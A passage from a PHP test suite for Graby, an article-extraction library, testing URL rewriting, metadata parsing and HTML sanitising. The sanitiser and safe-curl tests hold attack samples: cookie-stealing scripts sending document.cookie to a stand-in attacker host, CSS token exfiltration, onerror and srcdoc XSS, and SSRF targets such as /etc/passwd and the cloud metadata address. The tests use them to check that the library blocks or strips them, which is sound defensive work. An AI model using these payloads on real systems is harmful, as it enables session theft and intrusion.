'http://Alors%20que%20de%20nombreux%20indicateurs%20ont%20viré%20au%20rouge%20ces%20derniers%20mois,%20voilà%20une%20courbe%20qui%20regarde%20vers%20le%20haut.%20Le%20nombre%20de%20demandeurs%20d’emploi%20inscrits%20en%20formation%20atteint%20des%20sommets.%20En%20janvier%202021%20par%20exemple,%20110%20000%20chômeurs%20sont%20entrés%20en%20formation,%20soit%2087%20%%20de%20plus%20qu’en%20janvier%202020.%20On%20doit%20cette%20bonne%20nouvelle%20aux%20acteurs%20de%20la%20formation,%20qui%20ont%20mis%20le%20bleu%20de%20chauffe.%20Depuis%20le%20début%20de%20l’année,%20les%20formations%20financées%20par%20les%20conseils%20régionaux%20ont%20progressé%20de%2016%20%,%20et%20celles%20de%20Pôle%20Emploi%20de%2048%20%.%20Mais%20l’explication%20principale%20vient%20de%20la%20montée%20en%20puissance%20du%20Compte%20personnel%20de%20formation%20(CPF).%20Depuis%20début%202021,%20il%20est%20responsable%20de%2039%20%%20des%20inscriptions%20en%20formation,%20soit%20une%20hausse%20de%20163%20%%20par%20rapport%20à%202020.%20%20Il%20est%20encore%20trop%20tôt%20pour%20tirer%20un%20bilan%20complet%20de%20ce%20nouveau%20visage%20de%20la%20formation.%20Mais%20il%20convient%20de%20rester%20vigilant%20avant%20de%20s’en%20réjouir,%20car%20pour%20le%20moment,%20les%20bénéficiaires%20d’une%20formation%20CPF%20sont%20plus%20qualifiés%20et%20moins%20éloignés%20de%20l’emploi%20que%20dans%20les%20formations%20habituelles,%20explique%20Pôle%20Emploi.%20Les%20formations%20financées%20via%20la%20mobilisation%20du%20CPF%20ont%20également%20davantage%20pour%20objectif%20«%20le%20perfectionnement%20et%20l’élargissement%20de%20compétences%20»%20que%20dans%20les%20anciens%20dispositifs.%20Dans%20la%20mesure%20où%20la%20crise%20va%20durablement%20affaiblir%20certains%20secteurs,%20et%20en%20faire%20émerger%20d’autres,%20il%20n’est%20pas%20garanti%20que%20les%20formations%20de%20perfectionnement%20soient%20suffisantes.%20%20Vincent%20Grimault%20%20En%20savoir%20plus%20:%20Formation%20professionnelle%20:%20pourquoi%20ça%20marche%20si%20mal'],
        ];
    }

    /**
     * @dataProvider dataForMakeAbsoluteAttr
     */
    public function testMakeAbsoluteAttr(string $base, string $string, string $attr, string $expectedAttr, string $expectedResult): void
    {
        $graby = new Graby();

        $doc = new \DOMDocument();
        $doc->loadXML($string);

        /** @var \DOMElement */
        $e = $doc->documentElement;

        $reflection = new \ReflectionClass($graby::class);
        $method = $reflection->getMethod('makeAbsoluteAttr');

        $method->invokeArgs($graby, [new Uri($base), $e, $attr]);

        $this->assertSame($expectedResult, $e->getAttribute($expectedAttr));
    }

    /**
     * A malformed (but non-anchor, non-http) url makes the uri factory throw:
     * the attribute is then left untouched and the failure is logged.
     */
    public function testMakeAbsoluteAttrWithWrongUrl(): void
    {
        $logger = new Logger('foo');
        $handler = new TestHandler();
        $logger->pushHandler($handler);

        $graby = new Graby();
        $graby->setLogger($logger);

        $doc = new \DOMDocument();
        $doc->loadXML('<a href="//example.com:port/p">test</a>');

        /** @var \DOMElement */
        $e = $doc->documentElement;

        $reflection = new \ReflectionClass($graby::class);
        $method = $reflection->getMethod('makeAbsoluteAttr');

        $method->invokeArgs($graby, [new Uri('http://example.org'), $e, 'href']);

        // url is invalid so it can't be made absolute: kept as-is
        $this->assertSame('//example.com:port/p', $e->getAttribute('href'));
        $this->assertTrue($handler->hasInfoThatContains('Wrong content url'));
    }

    /**
     * @return iterable<array{string, string, string, string}>
     */
    public function dataForMakeAbsolute(): iterable
    {
        return [
            ['http://example.org', '<a href="/lol">test</a>', 'href', 'http://example.org/lol'],
            ['http://example.org', '<img src="/lol.jpg">test</img>', 'src', 'http://example.org/lol.jpg'],
            ['http://example.org', '<img src="//domain.com/lol.jpg">test</img>', 'src', 'http://domain.com/lol.jpg'],
            ['http://example.org', '<img src=" /path/to/image.jpg" />', 'src', 'http://example.org/path/to/image.jpg'],
            ['http://example.org', '<a href="/lol">test</a>', 'src', ''],
            ['http://example.org/folder/', '<img src="visual.jpg" />', 'src', 'http://example.org/folder/visual.jpg'],
        ];
    }

    /**
     * @dataProvider dataForMakeAbsolute
     */
    public function testMakeAbsolute(string $base, string $string, string $expectedAttr, string $expectedResult): void
    {
        $graby = new Graby();

        $doc = new \DOMDocument();
        $doc->loadXML($string);

        /** @var \DOMElement */
        $e = $doc->documentElement;

        $reflection = new \ReflectionClass($graby::class);
        $method = $reflection->getMethod('makeAbsolute');

        $method->invokeArgs($graby, [new Uri($base), $e]);

        $this->assertSame($expectedResult, $e->getAttribute($expectedAttr));
    }

    /**
     * Test on nested element: image inside a link.
     */
    public function testMakeAbsoluteMultiple(): void
    {
        $graby = new Graby();

        $doc = new \DOMDocument();
        $doc->loadXML('<a href="/lol"><img src=" /path/to/image.jpg" /></a>');

        /** @var \DOMElement */
        $e = $doc->documentElement;

        $reflection = new \ReflectionClass($graby::class);
        $method = $reflection->getMethod('makeAbsolute');

        $method->invokeArgs($graby, [new Uri('http://example.org'), $e]);

        $this->assertSame('http://example.org/lol', $e->getAttribute('href'));
        \assert($e->firstChild instanceof \DOMElement); // For PHPStan
        $this->assertNotNull($e->firstChild->attributes->getNamedItem('src'));
        $this->assertSame('http://example.org/path/to/image.jpg', $e->firstChild->attributes->getNamedItem('src')->nodeValue);
    }

    /**
     * A wrapper element (not itself a/img/iframe) holding several url-bearing
     * descendants of each kind: every descendant must be made absolute.
     */
    public function testMakeAbsoluteWithManyChildren(): void
    {
        $graby = new Graby();

        $doc = new \DOMDocument();
        $doc->loadXML(
            '<div>'
            . '<a href="/one">1</a>'
            . '<img src="/a.jpg" />'
            . '<p><a href="/two">2</a><iframe src="/frame" /></p>'
            . '<img src="/b.jpg" />'
            . '</div>'
        );

        /** @var \DOMElement */
        $e = $doc->documentElement;

        $reflection = new \ReflectionClass($graby::class);
        $method = $reflection->getMethod('makeAbsolute');

        $method->invokeArgs($graby, [new Uri('http://example.org'), $e]);

        $hrefs = [];
        foreach ($doc->getElementsByTagName('a') as $a) {
            $hrefs[] = $a->getAttribute('href');
        }
        $srcs = [];
        foreach ($doc->getElementsByTagName('img') as $img) {
            $srcs[] = $img->getAttribute('src');
        }
        foreach ($doc->getElementsByTagName('iframe') as $iframe) {
            $srcs[] = $iframe->getAttribute('src');
        }

        $this->assertSame(['http://example.org/one', 'http://example.org/two'], $hrefs);
        $this->assertSame(
            ['http://example.org/a.jpg', 'http://example.org/b.jpg', 'http://example.org/frame'],
            $srcs
        );
    }

    /**
     * @return iterable<string, array{string, string}>
     */
    public function dataForMakeAbsoluteSrcset(): iterable
    {
        yield 'pixel density' => ['/a.jpg 1x, b.jpg 2x', 'http://example.org/a.jpg 1x, http://example.org/post/b.jpg 2x'];
        yield 'no space after the comma' => ['/a.jpg 1x,/b.jpg 2x', 'http://example.org/a.jpg 1x,http://example.org/b.jpg 2x'];
        yield 'no descriptor' => ['/a.jpg', 'http://example.org/a.jpg'];
        yield 'no descriptor on the first url' => ['/a.jpg, /b.jpg 2x', 'http://example.org/a.jpg, http://example.org/b.jpg 2x'];
        yield 'commas in the url' => ['/c_fill,w_80/a.jpg 80w, /c_fill,w_160/a.jpg 160w', 'http://example.org/c_fill,w_80/a.jpg 80w, http://example.org/c_fill,w_160/a.jpg 160w'];
        yield 'new lines' => ["\n/a.jpg 1x,\n/b.jpg 2x\n", "\nhttp://example.org/a.jpg 1x,\nhttp://example.org/b.jpg 2x\n"];
        yield 'query string' => ['/a.jpg?w=80&h=60 80w', 'http://example.org/a.jpg?w=80&h=60 80w'];
        yield 'protocol relative' => ['//cdn.example.org/a.jpg 1x', 'http://cdn.example.org/a.jpg 1x'];
        yield 'already absolute' => ['https://cdn.example.org/a|b.jpg 1x, /b.jpg 2x', 'https://cdn.example.org/a|b.jpg 1x, http://example.org/b.jpg 2x'];
        yield 'data uri' => ['data:image/png;base64,AAAA 1x, /b.jpg 2x', 'data:image/png;base64,AAAA 1x, http://example.org/b.jpg 2x'];
        yield 'invalid url' => ['//:80 1x, /b.jpg 2x', '//:80 1x, http://example.org/b.jpg 2x'];
        yield 'empty' => ['', ''];
    }

    /**
     * @dataProvider dataForMakeAbsoluteSrcset
     */
    public function testMakeAbsoluteSrcset(string $srcset, string $expected): void
    {
        $graby = new Graby();

        $doc = new \DOMDocument();
        $img = $doc->createElement('img');
        $img->setAttribute('srcset', $srcset);

        $reflection = new \ReflectionClass($graby::class);
        $method = $reflection->getMethod('makeAbsolute');

        $method->invokeArgs($graby, [new Uri('http://example.org/post/'), $img]);

        $this->assertSame($expected, $img->getAttribute('srcset'));
    }

    /**
     * @dataProvider dataForSrcsetRewrite
     */
    public function testSrcsetInFetchedContent(bool $rewriteRelativeUrls, string $prefix): void
    {
        $graby = new Graby(new GrabyConfig(rewriteRelativeUrls: $rewriteRelativeUrls), new HttpMockClient());
        $graby->setContentAsPrefetched(
            '<html><body><h1>Article title</h1><article><p>' . str_repeat('Article content. ', 30) . '</p>'
            . '<figure><picture><source srcset="/a.webp 1x, /b.webp 2x" type="image/webp"></source><img src="/a.jpg" srcset="/a.jpg 1x, /b.jpg 2x" alt="Article image"></picture></figure>'
            . '</article></body></html>'
        );

        $html = $graby->fetchContent('https://example.com/picture-image')->getHtml();

        $this->assertStringContainsString('srcset="' . $prefix . '/a.webp 1x, ' . $prefix . '/b.webp 2x"', $html);
        $this->assertStringContainsString('srcset="' . $prefix . '/a.jpg 1x, ' . $prefix . '/b.jpg 2x"', $html);
    }

    /**
     * @return iterable<string, array{bool, string}>
     */
    public function dataForSrcsetRewrite(): iterable
    {
        yield 'enabled' => [true, 'https://example.com'];
        yield 'disabled' => [false, ''];
    }

    public function testContentLinksRemove(): void
    {
        $httpMockClient = new HttpMockClient();
        $httpMockClient->addResponse(new Response(
            200,
            ['Content-Type' => 'text/html'],
            '<article><p>' . str_repeat('This is an awesome text with some links, here there are the awesome', 7) . ' <a href="#links">links :)</a></p></article>'
        ));

        $graby = new Graby(new GrabyConfig(contentLinks: ContentLinks::Remove), $httpMockClient);

        $res = $graby->fetchContent('http://example.com');

        $this->assertEmpty($res->getLanguage());
        $this->assertSame('No title found', $res->getTitle());
        $this->assertStringContainsString('<p>' . str_repeat('This is an awesome text with some links, here there are the awesome', 7) . ' links :)</p>', $res->getHtml());
        $this->assertSame('http://example.com', (string) $res->getEffectiveResponse()->getEffectiveUri());
        $this->assertSame('This is an awesome text with some links, here there are the awesomeThis is an awesome text with some links, here there are the awesomeThis is an awesome text with some links, here there are the awesomeThis is an awesome text with some links, here there &hellip;', $res->getSummary());
        $this->assertStringContainsString('text/html', $res->getEffectiveResponse()->getResponse()->getHeaderLine('content-type'));
        $this->assertEmpty($res->getImage());
        $this->assertFalse($res->getIsNativeAd());
    }

    /**
     * @return iterable<array{string}>
     */
    public function dataForSafeCurl(): iterable
    {
        return [
            ['http://0.0.0.0:123'],
            ['http://127.0.0.1/server-status'],
            ['file:///etc/passwd'],
            ['ssh://localhost'],
            ['gopher://localhost'],
            ['telnet://localhost:25'],
            ['http://169.254.169.254/latest/meta-data/'],
            ['ftp://myhost.com'],
        ];
    }

    /**
     * @dataProvider dataForSafeCurl
     */
    public function testBlockedUrlBySafeCurl(string $url): void
    {
        $graby = new Graby();
        $res = $graby->fetchContent($url);

        $this->assertEmpty($res->getLanguage());
        $this->assertSame('No title found', $res->getTitle());
        $this->assertSame('[unable to retrieve full-text content]', $res->getHtml());
        $this->assertSame('[unable to retrieve full-text content]', $res->getSummary());
        $this->assertEmpty($res->getEffectiveResponse()->getResponse()->getHeaders());
        $this->assertEmpty($res->getImage());
        $this->assertFalse($res->getIsNativeAd());
        $this->assertSame(500, $res->getEffectiveResponse()->getResponse()->getStatusCode());
    }

    public function testErrorMessages(): void
    {
        $httpMockClient = new HttpMockClient();
        $httpMockClient->addResponse(new Response(200, [], 'yay'));

        $graby = new Graby(
            new GrabyConfig(
                errorMessage: 'Nothing found, hu?',
                errorMessageTitle: 'No title detected',
            ),
            $httpMockClient,
        );

        $res = $graby->fetchContent('example.com');

        $this->assertEmpty($res->getLanguage());
        $this->assertSame('No title detected', $res->getTitle());
        $this->assertSame('Nothing found, hu?', $res->getHtml());
        $this->assertSame('http://example.com', (string) $res->getEffectiveResponse()->getEffectiveUri());
        $this->assertSame('Nothing found, hu?', $res->getSummary());
        $this->assertEmpty($res->getEffectiveResponse()->getResponse()->getHeaders());
        $this->assertEmpty($res->getImage());
        $this->assertFalse($res->getIsNativeAd());
    }

    /**
     * @return iterable<array{string, string}>
     */
    public function dataWithAccent(): iterable
    {
        return [
            'host with accent' => ['http://pérotin.com/post/2009/06/09/SAV-Free-un-sketch-kafkaien', 'http://xn--protin-bva.com/post/2009/06/09/SAV-Free-un-sketch-kafkaien'],
            'url with accent 1' => ['https://en.wikipedia.org/wiki/Café', 'https://en.wikipedia.org/wiki/Caf%C3%A9'],
            'url with accent 2' => ['http://www.atterres.org/article/budget-2016-les-10-méprises-libérales-du-gouvernement', 'http://www.atterres.org/article/budget-2016-les-10-m%C3%A9prises-lib%C3%A9rales-du-gouvernement'],
            'url with accent 3' => ['http://www.pro-linux.de/news/1/23430/linus-torvalds-über-das-internet-der-dinge.html', 'http://www.pro-linux.de/news/1/23430/linus-torvalds-%C3%BCber-das-internet-der-dinge.html'],
        ];
    }

    /**
     * @dataProvider dataWithAccent
     */
    public function testUrlWithAccent(string $url, string $urlExpected): void
    {
        $graby = new Graby();

        $reflection = new \ReflectionClass($graby::class);
        $method = $reflection->getMethod('validateUrl');

        $res = $method->invokeArgs($graby, [$url]);

        $this->assertSame($urlExpected, (string) $res);
    }

    /**
     * @return iterable<array{string, string, bool}>
     */
    public function dataForCleanupHtml(): iterable
    {
        return [
            'nothing' => [
                'html',
                'html',
                true,
            ],
            'only_meta' => [
                '<html><meta content="/assets/lol.jpg" property="og:image" /><meta content="http://www.io.lol" property="og:url"/></html>',
                '',
                true,
            ],
            'multiplepage1' => [
                '<html><h2 class="primary">my title</h2><div class="story">my content</div><ul><li class="next"><a href="multiplepage1.com">next page</a></li></ul></html>',
                '<h2 class="primary">my title</h2><div class="story">my content</div><ul><li class="next"><a href="multiplepage1.com">next page</a></li></ul>',
                true,
            ],
            'script' => [
                '<html><body><h2 class="primary">my title</h2><div class="story">my content<script>window.location="http://attacker/?cookie="+document.cookie</script></div></body></html>',
                '<h2 class="primary">my title</h2><div class="story">my contentwindow.location="http://attacker/?cookie="+document.cookie</div>',
                true,
            ],
            'script_location_removed_from_long_text' => [
                '<html><body><div><p>Lorem ipsum dolor sit amet, consectetur adipisicing elit, sed do eiusmod tempor incididunt ut labore et dolore magna aliqua. Ut enim ad minim veniam, quis nostrud exercitation ullamco laboris nisi ut aliquip ex ea commodo consequat. Duis aute irure dolor in reprehenderit in voluptate velit esse cillum dolore eu fugiat nulla pariatur. Excepteur sint occaecat cupidatat non proident, sunt in culpa qui officia deserunt mollit anim id est laborum.</p><script>window.location="http://attacker/?cookie="+document.cookie</script><p>Lorem ipsum dolor sit amet, consectetur adipisicing elit, sed do eiusmod tempor incididunt ut labore et dolore magna aliqua. Ut enim ad minim veniam, quis nostrud exercitation ullamco laboris nisi ut aliquip ex ea commodo consequat. Duis aute irure dolor in reprehenderit in voluptate velit esse cillum dolore eu fugiat nulla pariatur. Excepteur sint occaecat cupidatat non proident, sunt in culpa qui officia deserunt mollit anim id est laborum.</p></div></body></html>',
                '<div><p>Lorem ipsum dolor sit amet, consectetur adipisicing elit, sed do eiusmod tempor incididunt ut labore et dolore magna aliqua. Ut enim ad minim veniam, quis nostrud exercitation ullamco laboris nisi ut aliquip ex ea commodo consequat. Duis aute irure dolor in reprehenderit in voluptate velit esse cillum dolore eu fugiat nulla pariatur. Excepteur sint occaecat cupidatat non proident, sunt in culpa qui officia deserunt mollit anim id est laborum.</p><p>Lorem ipsum dolor sit amet, consectetur adipisicing elit, sed do eiusmod tempor incididunt ut labore et dolore magna aliqua. Ut enim ad minim veniam, quis nostrud exercitation ullamco laboris nisi ut aliquip ex ea commodo consequat. Duis aute irure dolor in reprehenderit in voluptate velit esse cillum dolore eu fugiat nulla pariatur. Excepteur sint occaecat cupidatat non proident, sunt in culpa qui officia deserunt mollit anim id est laborum.</p></div>',
                false,
            ],
            'script_inject_removed_from_long_text' => [
                '<html><script src="http://attacker/malicious‑script.js"></script><body><div><p>Lorem ipsum dolor sit amet, consectetur adipisicing elit, sed do eiusmod tempor incididunt ut labore et dolore magna aliqua. Ut enim ad minim veniam, quis nostrud exercitation ullamco laboris nisi ut aliquip ex ea commodo consequat. Duis aute irure dolor in reprehenderit in voluptate velit esse cillum dolore eu fugiat nulla pariatur. Excepteur sint occaecat cupidatat non proident, sunt in culpa qui officia deserunt mollit anim id est laborum.</p></div></body></html>',
                '<p>Lorem ipsum dolor sit amet, consectetur adipisicing elit, sed do eiusmod tempor incididunt ut labore et dolore magna aliqua. Ut enim ad minim veniam, quis nostrud exercitation ullamco laboris nisi ut aliquip ex ea commodo consequat. Duis aute irure dolor in reprehenderit in voluptate velit esse cillum dolore eu fugiat nulla pariatur. Excepteur sint occaecat cupidatat non proident, sunt in culpa qui officia deserunt mollit anim id est laborum.</p>',
                false,
            ],
        ];
    }

    /**
     * @dataProvider dataForCleanupHtml
     */
    public function testCleanupHtml(string $html, string $expected, bool $withLog): void
    {
        $logger = new Logger('foo');
        $handler = new TestHandler();
        $logger->pushHandler($handler);

        $graby = new Graby(new GrabyConfig(debug: true));
        $graby->setLogger($logger);

        $cleanedHtml = $graby->cleanupHtml($html, new Uri('http://0.0.0.0'));

        $this->assertSame($expected, $cleanedHtml);

        if ($withLog) {
            $records = $handler->getRecords();

            $this->assertGreaterThan(1, $records);
        }
    }

    public function testEncodingUtf8ForTextPlainPage(): void
    {
        $graby = $this->getGrabyWithMock('/fixtures/content/malformed_UTF8_characters.txt');
        $res = $graby->fetchContent('http://www.ais.org/~jrh/acn/text/ACN8-1.txt');

        $this->assertTrue(false !== json_encode($res->getHtml()), json_last_error_msg());
    }

    public function testEmptyNodesRemoved(): void
    {
        $graby = $this->getGrabyWithMock('/fixtures/content/framablog.html');
        $res = $graby->fetchContent('https://framablog.org/2017/12/02/avancer-ensemble-vers-la-contribution/');

        // The initial treatment was encapsulating the content into the empty node
        // So we don't want to see that again
        $this->assertStringNotContainsString('<figure><p>Après un <em>icebreaker</em>', $res->getHtml());
    }

    public function testPictureSourcePreserved(): void
    {
        $graby = new Graby(client: new HttpMockClient());
        $graby->setContentAsPrefetched(
            '<html><body><h1>Article title</h1><article><p>' . str_repeat('Article content. ', 30) . '</p>'
            . '<figure><picture><source srcset="https://example.com/image.webp" type="image/webp"></source><img alt="Article image"></picture></figure>'
            . '</article></body></html>'
        );

        $result = $graby->fetchContent('https://example.com/picture-image');

        $this->assertStringContainsString('srcset="https://example.com/image.webp"', $result->getHtml());
        $this->assertStringContainsString('<img', $result->getHtml());
    }

    public function testEmptyImgNodesPreserved(): void
    {
        $graby = $this->getGrabyWithMock('/fixtures/content/empty-img-node.html');
        $res = $graby->fetchContent('https://example.com/empty-img-node');

        $this->assertStringContainsString('<img src="https://example.com/empty.jpg" alt="Empty node image" />', $res->getHtml());
    }

    public function testMetaAuthor(): void
    {
        $graby = $this->getGrabyWithMock('/fixtures/content/keithjgrant.html');
        $res = $graby->fetchContent('https://keithjgrant.com/posts/2018/06/resilient-declarative-contextual/');

        // The initial treatment was encapsulating the content into the empty node
        // So we don't want to see that again
        $authors = $res->getAuthors();
        $this->assertCount(1, $authors);
        $this->assertSame('Keith J. Grant', $authors[0]);
    }

    public function testJsonLd(): void
    {
        $graby = $this->getGrabyWithMock('/fixtures/content/20minutes-jsonld.html');
        $res = $graby->fetchContent('http://www.20minutes.fr/sport/football/2155935-20171022-stade-rennais-portugais-paulo-fonseca-remplacer-christian-gourcuff');

        $this->assertNotNull($res->getSummary());
        $this->assertSame(200, $res->getEffectiveResponse()->getResponse()->getStatusCode());
        $this->assertSame('Stade Rennais: Le Portugais Paulo Fonseca pour remplacer Christian Gourcuff?', $res->getTitle());
        $this->assertCount(1, $res->getAuthors());
        $this->assertSame('Jeremy Goujon', $res->getAuthors()[0]);
    }

    public function testKeepOlStartAttribute(): void
    {
        $graby = $this->getGrabyWithMock('/fixtures/content/timothysykes-keepol.html');
        $res = $graby->fetchContent('https://www.timothysykes.com/blog/10-things-know-short-selling/');

        $this->assertNotNull($res->getSummary());
        $this->assertSame(200, $res->getEffectiveResponse()->getResponse()->getStatusCode());
        $this->assertStringContainsString('<ol start="2">', $res->getHtml());
        $this->assertStringContainsString('<ol start="3">', $res->getHtml());
        $this->assertStringContainsString('<ol start="4">', $res->getHtml());
    }

    public function testContentWithXSS(): void
    {
        $graby = $this->getGrabyWithMock('/fixtures/content/gist-xss.html');
        $res = $graby->fetchContent('https://gist.githubusercontent.com/nicosomb/94d1e08c42baff9184c313d638de1195/raw/d63b0bc99225604a9f4b57bfea1cd7a538c8ceeb/gistfile1.txt');

        $this->assertStringNotContainsString('<script>', $res->getHtml());
    }

    public function testCleanupHtmlRemovesDeniedXssAttributes(): void
    {
        $graby = new Graby();
        $html = '<article>'
            . '<style>input[name=token][value^=a]{background:url(//attacker.example/token)}</style>'
            . '<div style="position:fixed;inset:0;z-index:2147483647;background:#fff">overlay</div>'
            . '<iframe src="https://example.com/embed" srcdoc="&lt;script&gt;alert(document.domain)&lt;/script&gt;"></iframe>'
            . '<img src="x" onerror="alert(1)" />'
            . '</article>';

        $cleanedHtml = $graby->cleanupHtml($html, new Uri('http://0.0.0.0'));

        $this->assertStringContainsString('<div>overlay</div>', $cleanedHtml);
        $this->assertStringContainsString('<iframe src="https://example.com/embed"></iframe>', $cleanedHtml);
        $this->assertStringContainsString('<img src="x" alt="image" />', $cleanedHtml);
        $this->assertStringNotContainsString('<style', $cleanedHtml);
        $this->assertStringNotContainsString('style=', $cleanedHtml);
        $this->assertStringNotContainsString('srcdoc=', $cleanedHtml);
        $this->assertStringNotContainsString('onerror=', $cleanedHtml);
    }

    public function testCleanupHtmlRemovesLinkElements(): void
    {
        $graby = new Graby();
        $html = '<article><link rel="stylesheet" href="https://example.com/style.css"><p>hello</p></article>';

        $cleanedHtml = $graby->cleanupHtml($html, new Uri('https://example.com/article'));

        $this->assertStringNotContainsString('<link', $cleanedHtml);
        $this->assertStringContainsString('<p>hello</p>', $cleanedHtml);
    }

    public function testBadUrl(): void
    {
        $graby = $this->getGrabyWithMock('/fixtures/content/bjori-404.html', 404);
        $res = $graby->fetchContent('https://bjori.blogspot.com/201');

        $this->assertNotNull($res->getSummary());
        $this->assertSame(404, $res->getEffectiveResponse()->getResponse()->getStatusCode());
        $this->assertEmpty($res->getLanguage());
        $this->assertSame('https://bjori.blogspot.com/201', (string) $res->getEffectiveResponse()->getEffectiveUri());
        $this->assertSame("bjori doesn't blog", $res->getTitle());
        $this->assertSame('[unable to retrieve full-text content]', $res->getHtml());
        $this->assertSame('[unable to retrieve full-text content]', $res->getSummary());
        $this->assertSame('text/html', $res->getEffectiveResponse()->getResponse()->getHeaderLine('content-type'));
        $this->assertEmpty($res->getImage());
    }

    /**
     * @return iterable<array{string, string, string}>
     */
    public function dataDate(): iterable
    {
        return [
            [
                'https://www.lemonde.fr/economie/article/2011/07/05/moody-s-abaisse-la-note-du-portugal-de-quatre-crans_1545237_3234.html',
                'lemonde-date.html',
                '2011-07-05T22:09:59+02:00',
            ],
            [
                'https://www.20minutes.fr/sport/football/2282359-20180601-video-france-italie-bleus-ambiancent-regalent-va-essayer-trop-enflammer',
                '20minutes-date.html',
                '2018-06-01T23:03:11+02:00',
            ],
        ];
    }

    /**
     * @dataProvider dataDate
     */
    public function testDate(string $url, string $file, string $expectedDate): void
    {
        $graby = $this->getGrabyWithMock('/fixtures/content/' . $file);
        $res = $graby->fetchContent($url);

        $this->assertNotNull($res->getSummary());
        $this->assertSame($expectedDate, $res->getDate());
    }

    /**
     * @return iterable<array{string, string, string[]}>
     */
    public function dataAuthors(): iterable
    {
        return [
            [
                'https://www.20minutes.fr/sport/football/2282359-20180601-video-france-italie-bleus-ambiancent-regalent-va-essayer-trop-enflammer',
                '20minutes-authors.html',
                ['Jean Saint-Marc'],
            ],
            [
                'https://www.liberation.fr/planete/2017/04/05/donald-trump-et-xi-jinping-tentative-de-flirt-en-floride_1560768',
                'liberation-authors.html',
                ['Raphaël Balenieri', 'Frédéric Autran'],
            ],
        ];
    }

    /**
     * @dataProvider dataAuthors
     *
     * @param string[] $expectedAuthors
     */
    public function testAuthors(string $url, string $file, array $expectedAuthors): void
    {
        $graby = $this->getGrabyWithMock(
            '/fixtures/content/' . $file,
            200,
            new GrabyConfig(
                extractor: new ContentExtractorConfig(
                    configBuilder: new ConfigBuilderConfig(
                        siteConfig: [__DIR__ . '/fixtures/site_config'],
                    ),
                ),
            ),
        );
        $res = $graby->fetchContent($url);

        $this->assertNotNull($res->getSummary());
        $this->assertSame($expectedAuthors, $res->getAuthors());
    }

    /**
     * Validated using the site_config in "tests/fixtures".
     */
    public function testIfPageContainsWithSinglePageLink(): void
    {
        $graby = $this->getGrabyWithMock(
            '/fixtures/content/timothysykes-keepol.html',
            200,
            new GrabyConfig(
                extractor: new ContentExtractorConfig(
                    configBuilder: new ConfigBuilderConfig(
                        siteConfig: [__DIR__ . '/fixtures/site_config'],
                    ),
                ),
            ),
        );
        $res = $graby->fetchContent('https://www.timothysykes.com/blog/10-things-know-short-selling/');

        $this->assertNotNull($res->getSummary());
        $this->assertSame(200, $res->getEffectiveResponse()->getResponse()->getStatusCode());
    }

    /**
     * Validated using the site_config in "tests/fixtures".
     */
    public function testIfPageContainsWithNextPageLink(): void
    {
        $graby = $this->getGrabyWithMock(
            '/fixtures/content/rollingstone.html',
            200,
            new GrabyConfig(
                debug: true,
                extractor: new ContentExtractorConfig(
                    configBuilder: new ConfigBuilderConfig(
                        siteConfig: [__DIR__ . '/fixtures/site_config'],
                    ),
                ),
            ),
        );
        $res = $graby->fetchContent('https://www.rollingstone.com/?redirurl=/politics/news/greed-and-debt-the-true-story-of-mitt-romney-and-bain-capital-20120829');

        $this->assertNotNull($res->getSummary());
        $this->assertSame(200, $res->getEffectiveResponse()->getResponse()->getStatusCode());
    }

    public function testImgNoReferrer(): void
    {
        $httpMockClient = new HttpMockClient();
        $httpMockClient->addResponse(new Response(
            200,
            ['Content-Type' => 'text/html'],
            '<html><body><h1>Hello world</h1><article><p><img src="http://example.com/hello.jpg"> ' . str_repeat('This is an awesome text with some links, here there are the awesome', 7) . '</p></article></body></html>'
        ));
        $httpMockClient->addResponse(new Response(
            200,
            ['Content-Type' => 'text/html'],
            '<html><body><h1>Hello world</h1><article><p><img src="http://example.com/hello.jpg"> ' . str_repeat('This is an awesome text with some links, here there are the awesome', 7) . '</p></article></body></html>'
        ));

        $graby = new Graby(new GrabyConfig(contentLinks: ContentLinks::Remove), $httpMockClient);

        $graby->toggleImgNoReferrer(true);
        $res = $graby->fetchContent('example.com');

        $doc = new \DOMDocument();
        $doc->loadXML($res->getHtml());

        /** @var \DOMElement */
        $item = $doc->getElementsByTagName('img')->item(0);

        $this->assertTrue($item->hasAttribute('referrerpolicy'));
        $this->assertSame('no-referrer', $item->getAttribute('referrerpolicy'));

        $graby->toggleImgNoReferrer(false);
        $res = $graby->fetchContent('example.com');

        $doc = new \DOMDocument();
        $doc->loadXML($res->getHtml());

        /** @var \DOMElement */
        $item = $doc->getElementsByTagName('img')->item(0);

        $this->assertFalse($item->hasAttribute('referrerpolicy'));
    }

    /**
     * @see https://github.com/j0k3r/graby/issues/223
     */
    public function testWithTooLongHtmlJitFail(): void
    {
        $graby = $this->getGrabyWithMock(
            '/fixtures/content/blog-oracle.html',
            200,
            new GrabyConfig(debug: true),
        );
        $res = $graby->fetchContent('https://blogs.oracle.com/dave/java-contended-annotation-to-help-reduce-false-sharing');

        $this->assertNotSame('[unable to retrieve full-text content]', $res->getSummary());
        $this->assertNotSame('No title found', $res->getTitle());
    }

    public function testPrefetchedContent(): void
    {
        $httpMockClient = new HttpMockClient();
        $graby = new Graby(new GrabyConfig(debug: true), $httpMockClient);

        $input = '<html><body><h1>This is my awesome article</h1><article><p>' . str_repeat('This is an awesome text with some links, here there are the awesome', 7) . '</p></article></body></html>';

        $graby->setContentAsPrefetched($input);
        $res = $graby->fetchContent('https://example.com/prefetched-content');

        $this->assertSame('This is my awesome article', $res->getTitle());
        $this->assertSame('https://example.com/prefetched-content', (string) $res->getEffectiveResponse()->getEffectiveUri());
        $this->assertStringContainsString('here there are the awesome', $res->getHtml());
    }

    /**
     * @return iterable<array{string, string, string}>
     */
    public function dataPrefetchedContentEncoding(): iterable
    {
        $utf8 = 'Café déjà vu — 日本語';
        $latin1 = "Caf\xE9 d\xE9j\xE0 vu";

        return [
            'UTF-8 without charset' => ['', $utf8, $utf8],
            'UTF-8 with charset' => ['<meta charset="UTF-8">', $utf8, $utf8],
            'Latin-1 with charset' => ['<meta charset="ISO-8859-1">', $latin1, 'Café déjà vu'],
            'Latin-1 without charset' => ['', $latin1, 'Café déjà vu'],
            'Latin-1 with HTTP-equivalent charset' => ['<meta http-equiv="Content-Type" content="text/html; charset=ISO-8859-1">', $latin1, 'Café déjà vu'],
        ];
    }

    /**
     * @dataProvider dataPrefetchedContentEncoding
     */
    public function testPrefetchedContentEncoding(string $meta, string $text, string $expected): void
    {
        $graby = new Graby(client: new HttpMockClient());
        $graby->setContentAsPrefetched(
            '<html><head>' . $meta . '</head><body><h1>Article title</h1><article><p>' . str_repeat($text . ' ', 20) . '</p></article></body></html>'
        );

        $result = $graby->fetchContent('https://example.com/prefetched-content');

